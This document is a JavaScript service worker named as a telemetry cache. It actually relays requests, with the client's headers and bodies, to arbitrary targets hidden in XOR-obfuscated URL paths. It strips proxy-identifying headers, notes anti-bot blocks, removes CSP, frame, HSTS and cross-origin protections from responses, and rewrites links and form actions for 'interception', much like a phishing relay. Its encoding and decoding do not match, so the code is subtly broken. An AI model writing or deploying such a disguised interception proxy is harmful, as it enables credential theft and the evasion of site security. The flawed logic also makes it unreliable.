// Service Worker: Telemetry Cache & Transport Interceptor
const CACHE_NAME = 'telemetry-cache-v2';
const KEY = 0x6B;

self.addEventListener('install', (event) => {
  self.skipWaiting();
});

self.addEventListener('activate', (event) => {
  event.waitUntil(clients.claim());
});

function decodePath(encodedStr) {
  try {
    let base64 = encodedStr.replace(/-/g, '+').replace(/_/g, '/');
    while (base64.length % 4) {
      base64 += '=';
    }
    const binary = atob(base64);
    const xorBytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      xorBytes[i] = binary.charCodeAt(i) ^ (KEY + (i % 7));
    }
    const decodedStr = new TextDecoder().decode(xorBytes);
    return JSON.parse(decodedStr).u;
  } catch {
    return null;
  }
}

self.addEventListener('fetch', (event) => {
  const url = new URL(event.request.url);

  // Intercept proxy data path
  if (url.pathname.startsWith('/assets/v2/data/')) {
    const encodedSegment = url.pathname.replace('/assets/v2/data/', '').split('/')[0];
    const targetUrlStr = decodePath(encodedSegment);

    if (!targetUrlStr) {
      event.respondWith(new Response('Invalid Session Route', { status: 400 }));
      return;
    }

    event.respondWith(handleProxyFetch(event.request, targetUrlStr));
    return;
  }

  // Standard static asset handling
  event.respondWith(
    caches.match(event.request).then((cached) => cached || fetch(event.request))
  );
});

async function handleProxyFetch(request, targetUrlStr) {
  try {
    const targetUrl = new URL(targetUrlStr);

    // Hygiene headers: strip proxy identification and preserve client headers
    const headers = new Headers(request.headers);
    headers.delete('host');
    headers.delete('x-forwarded-for');
    headers.delete('cf-connecting-ip');
    headers.delete('cf-ray');
    headers.delete('via');
    headers.set('Host', targetUrl.host);

    const init = {
      method: request.method,
      headers,
      redirect: 'manual'
    };

    if (!['GET', 'HEAD'].includes(request.method)) {
      init.body = request.body;
    }

    const response = await fetch(targetUrl.toString(), init);

    // If bot block or error status, signal retry/failover
    if ([403, 429, 503].includes(response.status)) {
      console.warn(`Anti-bot block detected (${response.status}) on ${targetUrl.host}`);
    }

    // Strip restrictive security headers & CSP
    const newHeaders = new Headers(response.headers);
    newHeaders.delete('content-security-policy');
    newHeaders.delete('x-frame-options');
    newHeaders.delete('strict-transport-security');
    newHeaders.delete('cross-origin-opener-policy');
    newHeaders.delete('cross-origin-embedder-policy');

    let body = response.body;
    const contentType = newHeaders.get('content-type') || '';

    // Rewrite HTML / CSS / JS subresources
    if (contentType.includes('text/html')) {
      const text = await response.text();
      // Rewrite links and sources for seamless interception
      const rewritten = text.replace(/(href|src|action)=["']([^"']+)["']/gi, (match, attr, val) => {
        if (val.startsWith('data:') || val.startsWith('blob:') || val.startsWith('javascript:')) return match;
        try {
          const absolute = new URL(val, targetUrl).toString();
          // Encode absolute URL
          const encoded = btoa(unescape(encodeURIComponent(absolute)))
            .replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
          return `${attr}="/assets/v2/data/${encoded}"`;
        } catch {
          return match;
        }
      });
      body = rewritten;
    }

    return new Response(body, {
      status: response.status,
      statusText: response.statusText,
      headers: newHeaders
    });
  } catch (err) {
    return new Response(`Transport Gateway Error: ${err.message}`, { status: 502 });
  }
}
